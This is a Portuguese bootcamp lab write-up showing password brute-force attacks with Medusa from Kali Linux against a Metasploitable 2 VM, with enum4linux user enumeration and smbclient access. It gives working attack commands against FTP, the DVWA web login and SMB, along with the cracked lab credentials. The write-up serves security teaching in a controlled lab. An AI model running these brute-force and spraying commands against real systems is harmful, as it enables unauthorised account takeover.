# Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

Repositório desenvolvido como parte de um desafio de projeto do Bootcamp Santander Cibersegurança da [Digital Innovation One](https://www.dio.me/).

## Objetivo 🎯
Neste desafio, explorei o uso do Kali Linux e Medusa  proporcionada para entender como funciona um ataque de Brute Force.

## Medusa

É uma ferramenta voltada para ataques de rede com foco em altíssima velocidade e boa escalabilidade. Suporta muitos protocolos. Muito utilizada quando há necessidade de testar muitos usuários e senhas em paralelo (múltiplas threads), adicionando novos protocolos com  facilidade, muito usado para auditoria e relatórios de teste. Também permite o uso de parâmetros personalizados de acordo com o protocolo.

Medusa funciona melhor com redes, não sendo tão adequado para a web.

## Montando o Ambiente

Criadas duas máquinas virtuais com Virtual Box da Oracle:
1. Kali Linux
2. Metasploitable 2

Kali Linux é uma distribuição Linux usada por profissionais de segurança.
Metasploitable é uma máquina virtual Linux baseada em Ubuntu com todos os tipos de vulnerabilidade de cibersegurança para o teste e aprendizado de profissionais de segurança. É um ambiente controlado.

## 1. Enumeração

A primeira etapa de qualquer auditoria é a enumeração, descobrir quais serviços estão disponíveis no sistema alvo. Aqui, usamos o nmap.

`` 
nmap -sV -p 22,22,80,445,139 192.168.56.10
``

O comando escaneia as várias portas potencialmente abertas seguido do IP do alvo na rede.

Segue abaixo as portas abertas descobertas no Metaspoitable:

| PORT | STATE | SERVICE | VERSION |
| :--- | :---- | :------ | :------ |
| 21/tcp | open | ftp | vsftpd 2.3.4 |
| 22/tcp | open | ssh | OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0) |
| 80/tcp | open | http | Apache httpd 2.2.8 ((Ubuntu) DAV/2) |
| 139/tcp | open | netbios-ssn | Samba smbd 3.X - 4.X (workgroup: WORKGROUP) |
| 445/tcp | open | netbios-ssn | Samba smbd 3.X - 4.X (workgroup: WORKGROUP) |

A versão dos sistemas está tão exposta quanto as portas abertas, sendo possível utilizar as vulnerabilidades de cada versão revelada.

![Tentando entrar pelo canal FTP](https://github.com/ShlomoChanoch/dio-medusa-brute-force/blob/main/assets/admin_pwd_found.png)

Nesse momento, nós supostamente "não sabemos" o login e a senha do Metasploitable, mas podemos descobrir com Brute Force e entrar no sistema.

## 2- Criando Nomes e Senhas Comuns em Diferentes Arquivos

Primeiro vamos criar um dicionário de possíveis alternativas para testar a segurança da máquina antes de ir diretamente ao Brute Force.

![Criando Dicionários](https://github.com/ShlomoChanoch/dio-medusa-brute-force/blob/main/assets/dictionaries.png)

Com isso, podemos preparar nosso ataque:

~~~
medusa -h 192.168.56.10 -U users.txt -P pass.txt -M ftp -t 6
~~~

* -h: ip do host
* -U: usuários
* -P: senhas
* -M: qual protocolo (ftp)
* -t: número de threads simultâneas

Não encontrei, porquê escrevi uma das senhas errado (masfadmin).
Mas lógico que foi de propósito ;D

### Com a senha digitada incorretamente no dicionário

![Com a senha digitada corretamente](https://github.com/ShlomoChanoch/dio-medusa-brute-force/blob/main/assets/no_name_neither_pwd.png)

## 3 - Entrando via Web

Aqui temos o site para tentar entrar no Metasploitable via porta HTTP. O Metasploitable não está conectado à internet, mas sua porta está aberta na rede, sendo possível a infiltração.

![DVWA](https://github.com/ShlomoChanoch/dio-medusa-brute-force/blob/main/assets/dvwa.png)

Ao falhar o login, descobrimos os parâmetros que o site permite ser acessado. Além disso, ele exibe uma mensagem de "Login failed". Podemos usar isso.

![Parâmetros de Login](https://github.com/ShlomoChanoch/dio-medusa-brute-force/blob/main/assets/failed_login.png)

Com os parâmetros, podemos usar outra forma de Brute Force:

~~~~
medusa -h 192.168.56.10 -U users.txt -P pass.txt -M http \ 
-m PAGE: '/dvwa/login.php' \ 
-m FORM: 'username=^USER&password=^PASS^&Login=Login' \ 
-m 'FAIL=Login failed' -t 6
~~~~

![Mais sucessos](https://github.com/ShlomoChanoch/dio-medusa-brute-force/blob/main/assets/more_successes.png)

## 4 - Ataque em cadeia, enumeração SMB + password spraying

É o que mais se usa para exploitar contra redes corporativas, ambientes de escritórios, servidores, arquivos e infrasestruturas críticas. O serviço SMB é um protocolo da rede Microsoft, utilizado para compartilhar arquivos, pastas, impressoras, também usado para realizar a autenticação de usuários comunicação entre máquinas Windows e Linux (via Samba). Pode ser usado como porta de entrada para compartilhar recursos em redes internas, então, mal configurado ou exposto à internet, o serviço SMB se torna um ponto crítico de vulnerabilidade.

Um cracker não vai sair abrindo entradas aleatoriamente. Ele vai tentar descobrir quais entradas existem e levam a coisas úteis para ele. Entrar a esmo pode gerar um alerta e fazê-lo desperdiçar tentativas e tempo. Antes de quaqluer ataque, deve-se confirmar quem são os usuários reais do sistema (enumeração de usuários).

Usando o Enum4Linux, é possível descobrir os usuários (e o nome de suas contas locais), políticas de senha e grupos de usuário se o serviço SMB estiver mal configurado (como frequentemente se vê por aí em servidores legados ou ambientes de testes).

``enum4linux -a 192.168.56.10 | tee enum4_output.txt``

* -a: O código tenta todas as técnicas possíveis de enumeração
* tee: grava o output do arquivo num arquivo enquanto exibe no terminal

### Lista de usuários no Metasploitable

~~~
user:[games] rid:[0x3f2]
user:[nobody] rid:[0x1f5]
user:[bind] rid:[0x4ba]
user:[proxy] rid:[0x402]
user:[syslog] rid:[0x4b4]
user:[user] rid:[0xbba]
user:[www-data] rid:[0x42a]
user:[root] rid:[0x3e8]
user:[news] rid:[0x3fa]
user:[postgres] rid:[0x4c0]
user:[bin] rid:[0x3ec]
user:[mail] rid:[0x3f8]
user:[distccd] rid:[0x4c6]
user:[proftpd] rid:[0x4ca]
user:[dhcp] rid:[0x4b2]
user:[daemon] rid:[0x3ea]
user:[sshd] rid:[0x4b8]
user:[man] rid:[0x3f4]
user:[lp] rid:[0x3f6]
user:[mysql] rid:[0x4c2]
user:[gnats] rid:[0x43a]
user:[libuuid] rid:[0x4b0]
user:[backup] rid:[0x42c]
user:[msfadmin] rid:[0xbb8]
user:[telnetd] rid:[0x4c8]
user:[sys] rid:[0x3ee]
user:[klog] rid:[0x4b6]
user:[postfix] rid:[0x4bc]
user:[service] rid:[0xbbc]
user:[list] rid:[0x434]
user:[irc] rid:[0x436]
user:[ftp] rid:[0x4be]
user:[tomcat55] rid:[0x4c4]
user:[sync] rid:[0x3f0]
user:[uucp] rid:[0x3fc]
~~~

### Ataque Brute Force com Medusa

``
medusa -h 192.168.56.10 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
``

* -M smbnt: padrão para atacar smb
* -t 2: dois usuários por vez
* -T 50: 50 hosts em paralelo


``
2025-10-17 15:49:11 ACCOUNT FOUND: [smbnt] Host: 192.168.56.10 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
``

Achou o usuário com acesso total.

## 5 - O acesso é real

Usando o smbclient, podemos entrar no Metasploitable através no Kali Linux.

``
mbclient -L //192.168.56.10 -U msfadmin
``

![Sistema penetrado](https://github.com/ShlomoChanoch/dio-medusa-brute-force/blob/main/assets/system_breached.png)

E é assim que a salsicha é feita.

## Outras Ferramentas

Aqui seguem outras ferramentas utilizadas por profissionais de segurança para simular ataques e ameaças.

* Hydra

Hydra é uma ferramenta feita para adivinhar e crackear login e senha. É uma das ferramentas mais populares e completas para ataque de brute force e é baseada em rede. O maior diferencial desta ferramenta é ter compatibilidade com mais de 50 protocolos diferentes, sendo muito versátil para testes de serviços como SSH, FTP, http, https, bancos de dados entre outros. Ela também é capaz de realizar ataques com múltiplas threads, permitindo testar várias combinações de senha simultaneamente.

* ncrack

Outra ferramenta é o ncrack, desenvolvido pela mesma equipe do nmap (ambas as ferramentas podem ser integradas). Também é compatível com diversos protocolos. O diferencial do ncrack é a otimização para latência de rede e largura de banda, ideal para ambientes distrbuídos (como microsserviços) e redes corporativas maiores. Também possui um modo stealth, tornando-se menos visível para sistemas de detecção.

* john

john é uma das ferramentas mais clássicas quando o assunto é quebra de senha offline (quando já se possui a Hash da Senha e quer descobrir a senha original a partir dela). Possui suporte para diversos tipos de Hash (excelente para quebrar a senha de um pdf e outros documentos protetidos). Ela pode executar ataques por dicionário, força bruta e ataques híbridos com regras de mutação. Não serve com ataques via rede.

* wpscan

O foco da wpscan, como diz o nome, é na auditoria e ataque de instalações do WordPress, descobrir vulnerabilidades conhecidas, identificar plugins, sistemas desatualizados e realizar ataques de força bruta contra o formulário de login do painel de administração. Contudo, ele é limitado ao WordPress.

* patator

Voltada para usuários mais experientes. É flexível e personalizável, permitindo configurar todos os aspectos do ataque. Bem modular e suporta múltiplos protocolos, capaz de ajustes finos contra defesas específicas. Exige conhecimento técnico.


## Conclusão

Não é preciso ser um gênio para invadir um sistema, e sim ter tempo e paciência diante de um sistema vulnerável. Não negligencie o básico. Use senhas fortes, mantenha as boas práticas de segurança para que as portas do sistema estejam sempre seguras.

